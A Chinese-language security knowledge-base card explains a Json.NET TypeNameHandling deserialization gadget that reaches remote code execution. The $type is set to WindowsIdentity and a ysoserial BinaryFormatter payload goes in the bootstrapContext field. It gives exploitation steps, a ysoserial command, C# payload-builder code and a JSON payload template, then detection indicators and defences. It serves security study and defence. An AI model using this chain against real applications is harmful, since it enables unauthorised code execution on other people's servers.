---
id: web-dotnet-deser-json-net-typenamehandling-windowsidentity-bootstrapcontext-rce
title: Json.NET TypeNameHandling 非 None + WindowsIdentity 二次反序列化：$type 设为 System.Security.Principal.WindowsIdentity、bootstrapContext 键放 base64 BinaryFormatter 载荷触发 RCE
type: scenario
domain: web
path: web/dotnet/deserialization
technique: json-net-typenamehandling-windowsidentity-bootstrapcontext-second-order-rce
tags:
- dotnet
- deserialization
- json.net
- newtonsoft
- typenamehandling
- windowsidentity
- claimsidentity
- iserializable
- binaryformatter
- gadget
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1348
  verified_at: '2026-12-17T06:20:52+08:00'
  notes: 已对照原文全文与图片核对：图12 WindowsIdentity 类声明（ClaimsIdentity, ISerializable, IDeserializationCallback, IDisposable 及 protected (SerializationInfo, StreamingContext) 构造）、图19 键常量 Prefix System.Security.ClaimsIdentity./BootstrapContextKey、图21 BootstrapContextKey 分支 Convert.FromBase64String(info.GetString(BootstrapContextKey)) 后 bf.Deserialize、图22 WindowsIdentityTest 的 info.SetType(typeof(WindowsIdentity)) + AddValue("System.Security.ClaimsIdentity.bootstrapContext", StrContent)、图23 ysoserial payload + TypeNameHandling.All/TypeNameAssemblyFormatHandling.Full 序列化、图25 JSON 监视（$type WpfApp1.WindowsIdentityTest 与 System.Security.ClaimsIdentity.bootstrapContext 键）、图18 反序列化先弹计算器并抛 SerializationException 未找到成员 m_userToken，均与卡片一致；TypeNameHandling 枚举、ObjectDataProvider 向量与原文一致；原文未给受影响版本、无 CVE；dedup 其余候选均为 different-entry/related（DataContractJsonSerializer、LosFormatter、ObjectDataProvider），非同一条链，dedup_review 成立。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-json-net-typenamehandling-windowsidentity-bootstrapcontext-rce/
draft: false
kb_aliases:
- Json.NET WindowsIdentity gadget
- Newtonsoft.Json WindowsIdentity 反序列化
- System.Security.ClaimsIdentity.bootstrapContext
- ISerializable Json.NET 二次反序列化
- WindowsIdentity bootstrapContext gadget
- WindowsIdentity Json.Net
---

## 一句话结论

Json.NET 开启 `TypeNameHandling`（非 None）时，除 ObjectDataProvider 外还有一条基于 ISerializable 的 gadget：把根对象 `$type` 设为 `System.Security.Principal.WindowsIdentity, mscorlib, ...`，并带 JSON 属性 `System.Security.ClaimsIdentity.bootstrapContext`（值为 ysoserial 生成的 BinaryFormatter 载荷 base64）；Json.NET 按 ISerializable 约定把 JSON 属性写入 SerializationInfo 并调用 WindowsIdentity/ClaimsIdentity 的反序列化构造逻辑，其中 `BootstrapContextKey` 分支 `Convert.FromBase64String` 后 `BinaryFormatter.Deserialize`，在随后抛异常（如“未找到成员 m_userToken”）之前触发内层 gadget 执行命令。

## 原理

- **Json.NET 非 None 时按 `$type` 实例化任意类型**：TypeNameHandling 为 Objects/Arrays/All/Auto 时，`$type` 字段的程序集限定类型名被解析并实例化。
- **WindowsIdentity 的 ISerializable 反序列化**：`System.Security.Principal.WindowsIdentity : ClaimsIdentity, ISerializable, IDeserializationCallback, IDisposable`，有 `protected WindowsIdentity(SerializationInfo info, StreamingContext context)` 构造函数，内部调 ClaimsIdentity 的 `Deserialize`。
- **bootstrapContext 二次反序列化**：ClaimsIdentity 的键常量 `Prefix = "System.Security.ClaimsIdentity."`、`BootstrapContextKey = Prefix + "bootstrapContext"` 等；Deserialize 中 `case BootstrapContextKey:` 执行 `using (MemoryStream ms = new MemoryStream(Convert.FromBase64String(info.GetString(BootstrapContextKey)))) { m_bootstrapContext = bf.Deserialize(ms, null, false); }`——把 SerializationInfo 里的 base64 字符串解码后交给 BinaryFormatter.Deserialize。
- **Json.NET 对 ISerializable 类型的行为**：遇到实现 ISerializable 的类型时，Json.NET 把 JSON 对象的属性（属性名作为 key）填进 SerializationInfo，然后调用其 (SerializationInfo, StreamingContext) 反序列化构造函数。因此 JSON 顶层写 `"System.Security.ClaimsIdentity.bootstrapContext":"<base64>"` 即原样进入 SerializationInfo（对应 GetObjectData 里 `info.AddValue("System.Security.ClaimsIdentity.bootstrapContext", strContent)`）。
- **payload 构造**：原文用自定义 `WindowsIdentityTest : ISerializable` 类，GetObjectData 中 `info.SetType(typeof(WindowsIdentity)); info.AddValue("System.Security.ClaimsIdentity.bootstrapContext", strContent);`，strContent 为 ysoserial 生成的反序列化 base64 载荷；用 `JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All, TypeNameAssemblyFormatHandling = TypeNameAssemblyFormatHandling.Full }` 序列化，再把 JSON 的 `$type` 从自定义类名改为 `System.Security.Principal.WindowsIdentity, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089`。
- **触发效果**：反序列化时内层命令先执行（原文实测弹计算器），随后抛 `System.Runtime.Serialization.SerializationException: 未找到成员"m_userToken"`——异常发生在内层执行之后，不影响利用。

## 触发条件

- 应用用 Json.NET（`JsonConvert.DeserializeObject` / `JsonSerializer`）反序列化攻击者可控 JSON，`TypeNameHandling` 为 All/Objects/Arrays/Auto 之一（非 None），且未用严格 `SerializationBinder` 白名单。
- 目标为 Windows 上的 .NET Framework（`System.Security.Principal.WindowsIdentity`、`System.Security.Claims.ClaimsIdentity` 在 mscorlib/System.Security.Claims 中可用）。
- 能构造并携带 ysoserial 生成的内层 BinaryFormatter 载荷（base64 较长，表单/JSON 体需允许长字符串）。

## 利用步骤

1. 用 ysoserial(.net) 生成内层 BinaryFormatter gadget（如 TextFormattingRunProperties：`ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "命令"`）的 base64 载荷。
2. 构造 JSON：`{"$type":"System.Security.Principal.WindowsIdentity, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089","System.Security.ClaimsIdentity.bootstrapContext":"<base64>"}`（或用原文方法：自定义 ISerializable 类 + Json.NET 序列化后改 `$type`）。
3. 把 JSON 发到 TypeNameHandling 非 None 的反序列化入口（原文案例：`POST /Default` 的 `value` 参数）。
4. Json.NET 实例化 WindowsIdentity → ClaimsIdentity.Deserialize 取 bootstrapContext → base64 解码 → `BinaryFormatter.Deserialize` → 内层 gadget 命令执行（随后可能抛“未找到成员 m_userToken”异常）。

## PoC

```csharp
// 原文构造辅助类：生成后再把 $type 改成 WindowsIdentity 完全限定名
[Serializable]
public class WindowsIdentityTest : ISerializable
{
    public WindowsIdentityTest(string strContent) { StrContent = strContent; }
    private string StrContent { get; }
    public void GetObjectData(SerializationInfo info, StreamingContext context)
    {
        info.SetType(typeof(WindowsIdentity));
        info.AddValue("System.Security.ClaimsIdentity.bootstrapContext", StrContent);
    }
}
// strContent = ysoserial 生成的 BinaryFormatter 载荷 base64
string obj1 = JsonConvert.SerializeObject(new WindowsIdentityTest(strContent),
    new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All,
        TypeNameAssemblyFormatHandling = TypeNameAssemblyFormatHandling.Full });
// obj1: {"$type":"WpfApp1.WindowsIdentityTest, WpfApp1, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null",
//       "System.Security.ClaimsIdentity.bootstrapContext":"AAEAAAD/////..."}
// 手工把 $type 改为：
//   "System.Security.Principal.WindowsIdentity, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
```

```json
{
  "$type": "System.Security.Principal.WindowsIdentity, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
  "System.Security.ClaimsIdentity.bootstrapContext": "AAEAAAD/////...(ysoserial BinaryFormatter base64 payload)"
}
```

```csharp
// 触发（TypeNameHandling 非 None）
JsonConvert.DeserializeObject<object>(payload, new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.Auto });
```

原文在 VS 调试中实测：反序列化后先弹计算器，再抛 SerializationException: 未找到成员 "m_userToken"（WindowsIdentity 反序列化继续读其他字段失败），不影响命令执行。未独立复测。

## 变体与关联

- 同 identity 二次反序列化 sink 的更多载体（ClaimsIdentity m_serializedClaims、RolePrincipal、SessionSecurityToken、SessionViewStateHistoryItem 等，及 LosFormatter/ObjectStateFormatter 入口）见 [[web-dotnet-deser-losformatter-objectstateformatter-claims-identity-second-order]]；同一 WindowsIdentity/ClaimsIdentity 链在 DataContractJsonSerializer（__type/WindowsPrincipal）下的用法见 [[web-dotnet-deser-datacontractjsonserializer-type-windowsprincipal-rce]]。
- 同入口（Json.NET TypeNameHandling 非 None）另一常用 gadget（体积更小）见 [[web-dotnet-deser-json-net-typenamehandling-objectdataprovider-rce]]；其他 Json.NET gadget：[[web-dotnet-deser-json-net-gettersecurityexception-propertygrid]]、[[web-dotnet-deser-json-net-serializationbinder-whitelist-bypass]]（WindowsIdentity 作为通过 binder 条件的类型）。
- 变体：ClaimsIdentity 的另外两个键 `System.Security.ClaimsIdentity.actor`、`System.Security.ClaimsIdentity.claims` 同样进入反序列化/base64 解码；`$type: WindowsPrincipal` 的 m_identity 也可落回 WindowsIdentity 链。
- 边界：TypeNameHandling=None、严格 binder、非 Windows/缺 System.Security.Claims 环境、请求体长度受限（base64 payload 较长）时不可用。

## 检测与防御

- 检测：请求体/日志出现 `$type` 且含 `WindowsIdentity`、`WindowsPrincipal`、`ClaimsIdentity`，或出现 `System.Security.ClaimsIdentity.bootstrapContext`/`actor`/`claims` 字段与超长 base64；异常栈出现 `SerializationException: 未找到成员 "m_userToken"`、`WindowsIdentity.Deserialize`。
- 防御：一律 `TypeNameHandling.None`；确需多态时用严格 `ISerializationBinder` 白名单（禁止身份/序列化基元类型）；生产环境禁用 BinaryFormatter（.NET 5+ 默认禁用；.NET Framework 用 AppContext Switch）；对反序列化输入做 JSON schema 校验与长度限制；WAF 仅辅助。
